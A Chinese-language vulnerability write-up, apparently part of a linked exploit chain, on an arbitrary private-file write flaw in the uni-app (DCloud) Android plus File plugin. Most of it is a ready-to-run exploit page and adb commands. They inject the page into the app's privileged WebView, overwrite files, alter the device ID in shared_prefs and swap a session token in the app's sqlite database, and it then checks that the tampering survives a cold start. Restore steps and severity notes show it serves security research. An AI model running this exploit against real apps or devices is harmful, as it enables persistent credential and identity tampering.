# uni-app(DCloud) 安卓 plus File 插件任意私有文件写 → shared_prefs 设备标识 / sqlite 会话 token 持久篡改

> 链条位置：
> - 上游入口：`uniapp-android-pandoraentry-exported-view-intent-privileged`（id 721）—— 导出 Activity 未校验 VIEW URL，把任意外部页面载入特权 WebView 并注入 plus 桥。
> - 同族读原语：`uniapp-android-plusbridge-private-file-read-sharedprefs-db`（id 722）—— 同一上下文里任意读私有文件。
> - **本条是写原语收口**：同一特权 WebView 内以应用自身 uid 任意创建/覆写私有文件，并能持久篡改应用自身信任的本地凭据。

## 结论（原语与能力边界）

在 plus 桥注入后的特权 WebView 里，File 插件（`io.dcloud.js.file.FileFeatureImpl`）对
`/data/data/<PKG>/` 下的路径**没有业务目录闸门**：

| 动作 | 调用形态 | 实测结果 |
|---|---|---|
| 文本写 | `pdr:["File","write",true]`，params `[path, data, offset]` | `files/`、`shared_prefs/` 落地，readback 命中 |
| 二进制写 | `pdr:["File","writeAsBinary",true]`，params `[path, base64, 0]` | 落地，readAsBase64 回读一致 |
| 官方 API | `plus.io.resolveLocalFileSystemURL` → `entry.createWriter()` | `onwriteend` 报 pos/len，文件落地 |
| 覆写 | 同路径 `write`，offset=0 | **截断到新长度**（29B 新值取代旧内容），不是追加 |
| 可写目录 | `files/`、`shared_prefs/`、`databases/`、`apps/<APPID>/dbfile/` | 均可写 |
| 被封目录 | `apps/<APPID>/www/` | `cb_fail {"code":4,...}`（checkPrivateDir），文件不落地 |
| 假成功 | `file://` 前缀路径、`/sdcard/...` | 回调 `cb_ok` 但磁盘无文件 |
| 无效动作 | 原生 `createWriter` 当作 action 直发 | 无回调（`no_callback`） |

路径形态：`/data/data/<PKG>/...` 与 `/data/user/0/<PKG>/...` 均可。
`../` 穿越形态在读取侧被拒（code 10），所以这里用的是**等价绝对路径**，不是穿越。

由此可达的实质影响（同一台设备内）：
1. 覆写 `shared_prefs/<APPID>.xml` 中的 `android_device_dcloud_id` 等设备标识；
2. 整库改写 `databases/DCStorage`（sqlite）中 `DC_<n>_storage` 表的会话 token；
3. `force-stop` 冷启动后，应用自身的 `plus.storage.getItem('token')` 读到的就是篡改值 ——
   篡改落在应用的信任路径上，可持久影响设备指纹与登录态。

定级 Medium：需要同设备触发（同设备恶意应用以显式 VIEW Intent 拉起导出 Activity，或持 adb），
不是远端零交互；但一旦触发，凭据篡改可持久留存。

## 前置条件

1. 设备/模拟器已安装目标 APK（实测 Android 5.0.2 / API 21；API 24+ 需注意 provider authority 冲突）。
2. 已能经导出入口把验证者页面载入该应用特权 WebView（见条目 721），页面内 `plus` / `_bridge` 为真。
3. 一个设备可达的 HTTP 服务（模拟器里宿主机是 `10.0.2.2`），用于投放页面并接收 beacon。
4. 取证用 adb（非必需于触发本身；`adb pull` 是唯一可靠的写成功判据）。

## 步骤

### 1. 验证者页面 `probe.html`（写原语 + 覆写 + 凭据篡改）

下面页面按顺序执行：文本写 → 覆写 → 二进制写 → shared_prefs 写 → `/data/user/0` 形态 →
`file://` 形态 → `apps/<APPID>/www` 阴性对照 → raw createWriter → plus.io FileWriter →
篡改设备标识 → 篡改 sqlite token → `/sdcard` 对照。每步 beacon 回传状态，便于失败定位。

```html
<!DOCTYPE html><html><head><meta charset="utf-8"><title>write primitive</title></head>
<body><pre id="out">booting</pre>
<script>
var LOG=[], NONCE=String(Date.now());
function beacon(tag, data){
  var s=(typeof data==='string')?data:JSON.stringify(data);
  if(s.length>1500) s=s.slice(0,1500)+'...(trunc)';
  LOG.push(tag+': '+s); document.getElementById('out').textContent=LOG.join('\n');
  try{ var x=new XMLHttpRequest(); x.open('GET','/beacon?t='+encodeURIComponent(tag)+'&d='+encodeURIComponent(s),true); x.send(); }catch(e){}
}
window.onerror=function(m,src,l){ beacon('jserror',{msg:String(m),src:src,l:l}); };
function ready(){ return !!(window.plus && window.plus.bridge && window._bridge); }

// wire 底层调用：action = write / writeAsBinary / readAsText / readAsBase64
function wire(action, params, tag, cb, timeoutMs){
  var done=false, timer=null;
  function fin(status, msg){
    if(done) return; done=true; if(timer) clearTimeout(timer);
    if(cb && cb._onRaw) cb._onRaw(status,msg);
    if(cb && cb._next) cb._next();
  }
  try{
    var cbid=plus.bridge.callbackId(function(m){ fin('cb_ok',(typeof m==='string')?m:JSON.stringify(m)); },
                                    function(m){ fin('cb_fail',(typeof m==='string')?m:JSON.stringify(m)); });
    var payload=JSON.stringify([cbid, params, null]);
    var spec='pdr:'+JSON.stringify(['File',action,true]);
    var ret=window._bridge.prompt(payload,spec);
    beacon(tag+'_sync',{action:action,ret:String(ret).slice(0,300)});
    timer=setTimeout(function(){ fin('no_callback',null); }, timeoutMs||5000);
  }catch(e){ fin('throw',String(e)); }
}

var P='/data/data/<PKG>/';           // ← 换成目标包名
var M_TXT='MARK_TEXT_'+NONCE;
var M_TXT2='MARK_OVERWRITE_'+NONCE;

function readback(path, tag, expect, next){
  wire('readAsText',[path,'UTF-8',0,-1],tag,{
    _onRaw:function(st,msg){
      var hit=(typeof msg==='string' && expect && msg.indexOf(expect)>=0);
      beacon(tag+'_result',{status:st, hit:hit, len:(typeof msg==='string')?msg.length:null,
        head:(typeof msg==='string')?msg.slice(0,160):null});
    },
    _next:next
  },5000);
}

var STEPS=[];
// S1: 文本写 files/
STEPS.push(function(n){
  var path=P+'files/probe_text.txt';
  wire('write',[path,M_TXT,0],'S1_write_text_files',{
    _next:function(){ setTimeout(function(){ readback(path,'S1_readback_files',M_TXT,n); },400); }
  });
});
// S2: 同路径 pos=0 覆写（验证截断）
STEPS.push(function(n){
  var path=P+'files/probe_text.txt';
  wire('write',[path,M_TXT2,0],'S2_overwrite_files',{
    _next:function(){ setTimeout(function(){ readback(path,'S2_readback_overwrite',M_TXT2,n); },400); }
  });
});
// S3: writeAsBinary
STEPS.push(function(n){
  var path=P+'files/probe_bin.dat';
  wire('writeAsBinary',[path,btoa(M_TXT),0],'S3_writeAsBinary',{
    _next:function(){ setTimeout(function(){
      wire('readAsBase64',[path,0,-1],'S3_readback_b64',{
        _onRaw:function(st,msg){
          var hit=false,dec='';
          try{ dec=atob(String(msg)); hit=dec.indexOf(M_TXT)>=0; }catch(e){}
          beacon('S3_result',{status:st,hit:hit,dec:(dec||'').slice(0,80)});
        },_next:n
      },5000);
    },400); }
  });
});
// S4: 在 shared_prefs 新建文件
STEPS.push(function(n){
  var path=P+'shared_prefs/probe_sp.xml';
  var xml='<?xml version=\'1.0\' encoding=\'utf-8\' standalone=\'yes\' ?>\n<map>\n    <string name="probe">'+M_TXT+'</string>\n</map>\n';
  wire('write',[path,xml,0],'S4_write_shared_prefs',{
    _next:function(){ setTimeout(function(){ readback(path,'S4_readback_sp',M_TXT,n); },400); }
  });
});
// S5: /data/user/0 路径形态
STEPS.push(function(n){
  var path='/data/user/0/<PKG>/files/probe_user0.txt';
  wire('write',[path,M_TXT,0],'S5_write_user0',{
    _next:function(){ setTimeout(function(){ readback(path,'S5_readback_user0',M_TXT,n); },400); }
  });
});
// S6: file:// 前缀（预期 cb_ok 但可能不落盘，必须 adb pull 核对）
STEPS.push(function(n){
  var path='file://'+P+'files/probe_fileurl.txt';
  wire('write',[path,M_TXT,0],'S6_write_fileurl',{
    _next:function(){ setTimeout(function(){
      wire('readAsText',[P+'files/probe_fileurl.txt','UTF-8',0,-1],'S6_readback_fileurl_target',{
        _onRaw:function(st,msg){ beacon('S6_result',{status:st,contentLen:(typeof msg==='string')?msg.length:null,
          hit:(typeof msg==='string' && msg.indexOf(M_TXT)>=0)}); },_next:n
      },5000);
    },400); }
  });
});
// S7: 阴性对照 apps/<APPID>/www（预期 checkPrivateDir code 4）
STEPS.push(function(n){
  var path=P+'apps/<APPID>/www/probe_www.txt';
  wire('write',[path,M_TXT,0],'S7_write_apps_www',{
    _next:function(){ setTimeout(function(){
      wire('readAsText',[path,'UTF-8',0,-1],'S7_readback_apps_www',{
        _onRaw:function(st,msg){ beacon('S7_result',{status:st,contentLen:(typeof msg==='string')?msg.length:null,
          hit:(typeof msg==='string' && msg.indexOf(M_TXT)>=0)}); },_next:n
      },5000);
    },400); }
  });
});
// S8: raw action createWriter（不是原生 action，预期无回调）
STEPS.push(function(n){
  wire('createWriter',[P+'files/probe_cw.txt'],'S8_raw_createWriter',{
    _onRaw:function(st,msg){ beacon('S8_result',{status:st,msg:String(msg).slice(0,200)}); },_next:n
  },5000);
});
// S9: 官方 plus.io FileWriter
STEPS.push(function(n){
  var path=P+'files/probe_plus.txt';
  try{
    plus.io.resolveLocalFileSystemURL(P+'files/', function(dir){
      dir.getFile('probe_plus.txt',{create:true},function(entry){
        entry.createWriter(function(w){
          w.onwriteend=function(){
            beacon('S9_plusio_writeend',{path:w.fileName,pos:w.position,len:w.length});
            setTimeout(function(){ readback(path,'S9_readback_plusio',M_TXT,n); },400);
          };
          w.onerror=function(e){ beacon('S9_plusio_error',{code:e&&e.code,msg:e&&e.message}); n(); };
          w.write(M_TXT);
        },function(e){ beacon('S9_createWriter_fail',{code:e&&e.code,msg:e&&e.message}); n(); });
      },function(e){ beacon('S9_getFile_fail',{code:e&&e.code,msg:e&&e.message}); n(); });
    },function(e){ beacon('S9_resolve_fail',{code:e&&e.code,msg:e&&e.message}); n(); });
  }catch(e){ beacon('S9_throw',String(e)); n(); }
});
// S10: 等长篡改 shared_prefs/<APPID>.xml 的设备标识
STEPS.push(function(n){
  var path=P+'shared_prefs/<APPID>.xml';
  wire('readAsText',[path,'UTF-8',0,-1],'S10_read_sp_main',{
    _onRaw:function(st,msg){
      if(st!=='cb_ok'||typeof msg!=='string'){ beacon('S10_abort',{status:st}); return; }
      // 注意：原值与替换值必须等长，避免破坏 XML 结构
      var m=msg.match(/android_device_dcloud_id">([0-9A-Fa-f]{16,})</);
      if(!m){ beacon('S10_no_key',{}); n(); return; }
      var orig=m[1], repl=('F0000000'+NONCE).slice(0,orig.length);   // 同长度标记
      var mod=msg.replace(orig,repl);
      beacon('S10_craft',{origLen:orig.length,repl:repl,lenBefore:msg.length,lenAfter:mod.length});
      wire('write',[path,mod,0],'S10_write_sp_tamper',{
        _next:function(){ setTimeout(function(){
          wire('readAsText',[path,'UTF-8',0,-1],'S10_readback_sp_tamper',{
            _onRaw:function(st2,msg2){ beacon('S10_result',{status:st2,hitMarker:(typeof msg2==='string'&&msg2.indexOf(repl)>=0),
              len:(typeof msg2==='string')?msg2.length:null}); },_next:n
          },5000);
        },400); }
      });
    },_next:null
  });
});
// S11: 等长篡改 databases/DCStorage 里的会话 token（先整库 base64 读出）
STEPS.push(function(n){
  var path=P+'databases/DCStorage';
  var TOKEN='<REDACTED_TOKEN>';       // ← 目标实际 token，做等长替换
  wire('readAsBase64',[path,0,-1],'S11_read_db_b64',{
    _onRaw:function(st,msg){
      if(st!=='cb_ok'||typeof msg!=='string'){ beacon('S11_abort',{status:st}); return; }
      var bin;
      try{ bin=atob(msg); }catch(e){ beacon('S11_atob_fail',String(e)); return; }
      var idx=bin.indexOf(TOKEN);
      beacon('S11_scan',{bytes:bin.length,tokenIdx:idx});
      if(idx<0){ beacon('S11_token_not_found',{}); n(); return; }
      var repl=('FEDCBA9876543210'+NONCE).slice(0,TOKEN.length);       // 同长度标记
      var mod=bin.substring(0,idx)+repl+bin.substring(idx+TOKEN.length);
      var b64;
      try{ b64=btoa(mod); }catch(e){ beacon('S11_btoa_fail',String(e)); return; }
      wire('writeAsBinary',[path,b64,0],'S11_write_db_tamper',{
        _next:function(){ setTimeout(function(){
          wire('readAsBase64',[path,0,-1],'S11_readback_db',{
            _onRaw:function(st2,msg2){
              var ok=false; try{ ok=atob(String(msg2)).indexOf(repl)>=0; }catch(e){}
              beacon('S11_result',{status:st2,markerPresent:ok});
            },_next:n
          },8000);
        },500); }
      },8000);
    },_next:null
  },8000);
});
// S12: /sdcard 对照（预期 cb_ok 但无落盘）
STEPS.push(function(n){
  var path='/sdcard/probe_sd.txt';
  wire('write',[path,M_TXT,0],'S12_write_sdcard',{
    _next:function(){ setTimeout(function(){ readback(path,'S12_readback_sdcard',M_TXT,n); },400); }
  });
});

function runFrom(i){
  if(i>=STEPS.length){ beacon('done',{steps:STEPS.length,nonce:NONCE}); return; }
  try{ STEPS[i](function(){ setTimeout(function(){ runFrom(i+1); },500); }); }
  catch(e){ beacon('step_throw',{i:i,msg:String(e)}); setTimeout(function(){ runFrom(i+1); },500); }
}
var waited=0;
(function boot(){
  if(ready()){ beacon('ready',{plus:!!window.plus,bridge:!!window._bridge,href:location.href,nonce:NONCE}); runFrom(0); return; }
  waited+=500;
  if(waited>20000){ beacon('abort',{reason:'bridge not ready'}); return; }
  setTimeout(boot,500);
})();
</script></body></html>
```

起服务（beacon 落在访问日志，或用自定义 handler 写 `beacon.log`）：

```bash
python3 -m http.server 18504 --bind 127.0.0.1
```

### 2. 投递到特权 WebView

```bash
adb shell am start -n <PKG>/io.dcloud.PandoraEntry \
  -a android.intent.action.VIEW \
  -d http://10.0.2.2:18504/probe.html
```

判据：beacon 出现 `ready {"plus":true,"bridge":true}`；`adb shell dumpsys window | grep mCurrentFocus`
应为 `io.dcloud.PandoraEntryActivity`；HTTP 日志 UA 含 `uni-app Html5Plus/1.0`。

### 3. 写 / 覆写（回读 + 磁盘双判）

```js
var cbid = plus.bridge.callbackId(ok, fail);
window._bridge.prompt(
  JSON.stringify([cbid, ['/data/data/<PKG>/files/probe_text.txt', 'MARK', 0], null]),
  'pdr:' + JSON.stringify(['File','write',true])
);
```

- 判据 A：`readAsText [path,'UTF-8',0,-1]` 回读含标记；
- 判据 B（必须）：`adb pull /data/data/<PKG>/files/probe_text.txt` 字节命中；
- 覆写：同路径再 `write` 一次、offset=0，磁盘文件长度变为新值长度 —— 证明是截断覆写而非追加。

### 4. 篡改 shared_prefs 设备标识

```bash
adb pull /data/data/<PKG>/shared_prefs/<APPID>.xml   # 先留原始件与 md5
```

页面内 `readAsText` 取原文 → 对 `android_device_dcloud_id` 做**等长**替换 →
`write [path, mod, 0]`。落地后：

```bash
adb pull /data/data/<PKG>/shared_prefs/<APPID>.xml
grep -o 'android_device_dcloud_id">[^<]*' <APPID>.xml
```

判据：readback `hitMarker=true` 且 adb pull 的磁盘 XML 含替换值。

### 5. 篡改 sqlite 会话 token（`databases/DCStorage`）

```js
// 1) 整库 base64 读出：pdr:["File","readAsBase64",true]，params [path,0,-1]
// 2) atob → 在字节流中定位 token → 同长度替换 → btoa
// 3) pdr:["File","writeAsBinary",true]，params [path, b64, 0]
```

落盘后取证：

```bash
adb pull /data/data/<PKG>/databases/DCStorage
sqlite3 DCStorage '.tables'
sqlite3 DCStorage "select * from DC_<n>_storage;"    # 表名按目标实际
```

判据：`sqlite3` 查出的 token 为替换值（而不是页面回传值）——
**只信磁盘**。替换必须等长，否则可能破坏 sqlite 页结构（本例 token 19B → 19B）。

### 6. 冷启动验证持久性（决定性判据）

```bash
adb shell am force-stop <PKG>
adb shell am start -n <PKG>/io.dcloud.PandoraEntry \
  -a android.intent.action.VIEW -d http://10.0.2.2:18504/probe6.html   # 页面里读 plus.storage
```

页面：

```js
beacon('storage', { token: plus.storage.getItem('token'),
                    keys: plus.storage.getAllKeys ? plus.storage.getAllKeys() : null });
```

判据：返回的 `token` 是篡改值（本例为注入的标记串）。
这证明篡改不是内存态，并且 `plus.storage`（底层读写 `databases/DCStorage` 的 sqlite）
在冷启动后信任该值 —— 即客户端凭据篡改落在应用自身的信任路径上。

### 7. 复原

回推原始 `DCStorage`（核对 md5）与原始 `shared_prefs/<APPID>.xml`，删除所有探测文件，
避免污染目标设备后续测试基线。

## 判据汇总（缺一不算成立）

1. 页面运行在应用特权 WebView：`mCurrentFocus=io.dcloud.PandoraEntryActivity` + UA 含 `uni-app Html5Plus/1.0`。
2. `plus` / `_bridge` 为真（`ready` beacon）。
3. 写入后 `readAsText` 回读命中标记；覆写场景长度变为新值长度（截断）。
4. `adb pull` 后磁盘字节命中 —— **回调 `cb_ok` 单独不算**。
5. 凭据篡改场景：`sqlite3` / `grep` 直接查磁盘，值已变。
6. 持久性：`force-stop` 冷启动后 `plus.storage.getItem('token')` 返回篡改值。

## 阴性对照 / 影响边界（别过度定级）

- `apps/<APPID>/www/` 写入 → `cb_fail {"code":4,"message":"not allowed ..."}`（checkPrivateDir），
  文件不落盘 → **不能植入 www 资源**（无法借此把恶意页面/JS 做成应用自带的持久入口）。
- `apps/<APPID>/dbfile/` 可写，`apps/<APPID>/www/` 不可写 —— 说明闸门是目录级而非全盘禁止。
- `file://` 前缀路径与 `/sdcard/...` 写入会返回 `cb_ok "24"` 之类成功值，但 `adb pull` 无文件
  → **假成功**；线上判据必须落到磁盘。
- 原生 `createWriter` 直接当 action 发 → 无回调；`createWriter` 只是 `plus.io` JavaScript 侧的方法，
  不是桥 action。
- 触发面是**同设备**：同设备恶意应用以显式 VIEW Intent 拉起导出 Activity，或具备 adb 触发条件；
  不是远端零交互。若目标把 token 与服务端设备指纹强绑定，篡改后的实际收益需再评估。

## 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `plus=false` / `_bridge` undefined | 桥注入有约 2s 延迟；至少等 2~3 个 beacon 周期，并确认焦点是 PandoraEntryActivity。 |
| `cb_fail code=10 execution error` | 路径用了 `../` 穿越形态；改等价绝对路径 `file:///data/data/<PKG>/...` 或裸绝对路径。 |
| `cb_fail code=4 not allowed` | 命中 checkPrivateDir 白名单外的目录（典型 `apps/<APPID>/www`）；换 `files/`、`shared_prefs/`、`databases/`。 |
| 回调 `cb_ok` 但 adb pull 没文件 | 用了 `file://` 前缀或 `/sdcard`；写私有目录时用裸绝对路径。 |
| `no_callback` | action 名写错（如把 `createWriter` 当 action）；正确 action 是 `write` / `writeAsBinary` / `readAsText` / `readAsBase64`。 |
| 改完 XML 应用启动异常 | 替换长度与原值不一致、破坏了 XML/sqlite 结构；**必须等长替换**，并在写前保存原始件与 md5。 |
| `readAsBase64` 返回被截断 | beacon 有长度上限；改为本地写回或分片，Wire 的 base64 全量串优先。 |
| 冷启动后 token 变回原值 | 应用有其他持久化副本（服务端下发覆盖、另一份存储）或写的是缓存库；核对应用启动后实际读写的表/文件。 |
